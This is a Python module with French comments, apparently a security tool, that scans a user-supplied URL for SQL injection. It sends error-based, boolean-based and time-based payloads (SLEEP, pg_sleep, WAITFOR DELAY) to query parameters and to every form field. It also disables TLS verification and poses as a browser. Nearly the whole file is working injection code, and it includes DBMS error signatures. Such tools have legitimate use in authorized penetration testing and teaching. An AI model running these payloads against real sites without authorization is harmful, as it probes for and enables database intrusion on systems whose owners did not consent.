"""
Module: sqli_scanner.py
Description: Scanner de vulnérabilités SQL Injection avancé (Error-based, Boolean-based, Time-based).
"""

import requests
import urllib3
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin
from bs4 import BeautifulSoup
from typing import List, Tuple, Optional, Dict

from tool_style import ToolStyle

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLiScanner:
    """Détection SQLi via plusieurs techniques d'injection."""

    DEFAULT_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"

    # 1. Error-Based Payloads
    ERROR_PAYLOADS = ["'", "\"", "')", "\")", "`;", "\\"]

    # 2. Boolean-Based Payloads (Paires Vrai/Faux)
    BOOLEAN_PAIRS = [
        ("' AND 1=1--", "' AND 1=2--"),
        ("\" AND 1=1--", "\" AND 1=2--"),
        ("' OR '1'='1", "' OR '1'='2"),
    ]

    # 3. Time-Based Payloads (Attente de 5 secondes)
    TIME_PAYLOADS = {
        "MySQL": "SLEEP(5)",
        "PostgreSQL": "pg_sleep(5)",
        "MS SQL Server": "WAITFOR DELAY '0:0:5'",
        "Oracle": "dbms_pipe.receive_message(('a'),5)",
        "Generic": "'; WAITFOR DELAY '0:0:5'--",
    }

    DBMS_ERRORS = {
        "MySQL": ["you have an error in your sql syntax", "warning: mysql", "mysql_fetch_array()"],
        "PostgreSQL": ["pg_query()", "syntax error at or near", "unterminated quoted string"],
        "Microsoft SQL Server": ["unclosed quotation mark after the character string", "odbc sql server driver"],
        "Oracle": ["ora-01756", "ora-00933"],
        "SQLite": ["sqlite3.operationalerror:", "sqlite_error"]
    }

    def __init__(self, timeout: float = 10.0) -> None:
        self.style = ToolStyle()
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": self.DEFAULT_UA})
        self.session.verify = False
        self.vulns_found = 0

    def _request(self, method: str, url: str, data: Dict = None, params: Dict = None) -> Optional[requests.Response]:
        try:
            if method.upper() == "POST":
                return self.session.post(url, data=data, timeout=self.timeout)
            return self.session.get(url, params=params, timeout=self.timeout)
        except Exception as e:
            self.style.notify_debug(f"Erreur requête {method} sur {url}: {e}")
            return None

    def _detect_error(self, text: str) -> Optional[str]:
        text_lower = text.lower()
        for dbms, errors in self.DBMS_ERRORS.items():
            for error in errors:
                if error in text_lower:
                    return dbms
        return None

    def test_error_based(self, url: str, param_name: str, current_value: str, method: str = "GET", base_data: Dict = None) -> bool:
        """Teste l'injection basée sur les erreurs."""
        for payload in self.ERROR_PAYLOADS:
            test_val = f"{current_value}{payload}"
            
            if method == "GET":
                resp = self._request("GET", url, params={param_name: test_val})
            else:
                data = base_data.copy()
                data[param_name] = test_val
                resp = self._request("POST", url, data=data)

            if resp and (dbms := self._detect_error(resp.text)):
                self.style.notify_error(f"SQLi Error-based ({dbms}) sur '{param_name}' avec '{payload}'")
                return True
        return False

    def test_boolean_based(self, url: str, param_name: str, current_value: str, method: str = "GET", base_data: Dict = None) -> bool:
        """Teste l'injection aveugle basée sur le contenu (booléen)."""
        for true_payload, false_payload in self.BOOLEAN_PAIRS:
            # 1. Requête "Vrai"
            val_true = f"{current_value}{true_payload}"
            if method == "GET":
                resp_true = self._request("GET", url, params={param_name: val_true})
            else:
                d = base_data.copy(); d[param_name] = val_true
                resp_true = self._request("POST", url, data=d)
            
            if not resp_true: continue

            # 2. Requête "Faux"
            val_false = f"{current_value}{false_payload}"
            if method == "GET":
                resp_false = self._request("GET", url, params={param_name: val_false})
            else:
                d = base_data.copy(); d[param_name] = val_false
                resp_false = self._request("POST", url, data=d)

            if not resp_false: continue

            # Comparaison simplifiée : si la réponse VRAI est différente de la réponse FAUX
            # (en longueur ou contenu), il y a de fortes chances qu'il y ait une injection.
            if len(resp_true.text) != len(resp_false.text):
                self.style.notify_error(f"SQLi Boolean-based suspectée sur '{param_name}'")
                return True
        return False

    def test_time_based(self, url: str, param_name: str, current_value: str, method: str = "GET", base_data: Dict = None) -> bool:
        """Teste l'injection aveugle basée sur le temps."""
        for dbms, payload in self.TIME_PAYLOADS.items():
            full_payload = f"{current_value}' AND {payload}--"
            
            start = time.time()
            if method == "GET":
                resp = self._request("GET", url, params={param_name: full_payload})
            else:
                data = base_data.copy(); data[param_name] = full_payload
                resp = self._request("POST", url, data=data)
            duration = time.time() - start

            if duration >= 4.5: # On a demandé 5 secondes
                self.style.notify_error(f"SQLi Time-based ({dbms}) sur '{param_name}'")
                return True
        return False

    def scan_url_params(self, url: str):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if not params: return

        self.style.notify_info(f"Analyse des paramètres GET : {list(params.keys())}")
        for p in params:
            val = params[p][0]
            if self.test_error_based(url, p, val) or \
               self.test_boolean_based(url, p, val) or \
               self.test_time_based(url, p, val):
                self.vulns_found += 1

    def scan_forms(self, url: str):
        """
        Détecte les formulaires sur la page et injecte des payloads SQLi.
        Gère les formulaires GET et POST.
        """
        resp = self._request("GET", url)
        if not resp: return
        
        soup = BeautifulSoup(resp.text, 'html.parser')
        forms = soup.find_all('form')
        if not forms: return

        self.style.notify_info(f"Détection de {len(forms)} formulaire(s)")
        for i, form in enumerate(forms, 1):
            action = form.get('action') or ""
            method = form.get('method', 'get').lower()
            target_url = urljoin(url, action)
            
            # Identification de tous les points d'entrée possibles
            fields = []
            base_data = {}
            for tag in form.find_all(['input', 'textarea', 'select', 'button']):
                name = tag.get('name')
                if not name:
                    continue
                
                tag_type = tag.get('type', '').lower()
                # On cible les champs de texte et les boutons de soumission (parfois vulnérables)
                if tag.name in ('textarea', 'select') or tag_type in ('text', 'search', 'submit', ''):
                    fields.append(name)
                    base_data[name] = tag.get('value', 'test')
                else:
                    base_data[name] = tag.get('value', '')

            self.style.notify_info(f"Form #{i} ({method.upper()}) -> {target_url}")
            for p in fields:
                # On teste les 3 grandes familles d'injection SQL
                if self.test_error_based(target_url, p, base_data[p], method, base_data) or \
                   self.test_boolean_based(target_url, p, base_data[p], method, base_data) or \
                   self.test_time_based(target_url, p, base_data[p], method, base_data):
                    self.vulns_found += 1

    def scan(self, url: str) -> dict:
        self.style.notify_info(f"Démarrage du scan SQLi complet sur : {url}")
        self.vulns_found = 0
        
        self.scan_url_params(url)
        self.scan_forms(url)

        if self.vulns_found == 0:
            self.style.notify_success("Aucune faille SQLi détectée.")
        else:
            self.style.notify_warning(f"Scan terminé : {self.vulns_found} vulnérabilité(s) identifiée(s).")

        return {
            "url": url,
            "vulnerabilities": self.vulns_found,
            "status": "VULNERABLE" if self.vulns_found > 0 else "SECURE"
        }

if __name__ == "__main__":
    import sys
    scanner = SQLiScanner()
    target = input("URL à scanner > ").strip()
    if target:
        if not target.startswith("http"): target = "http://" + target
        scanner.scan(target)
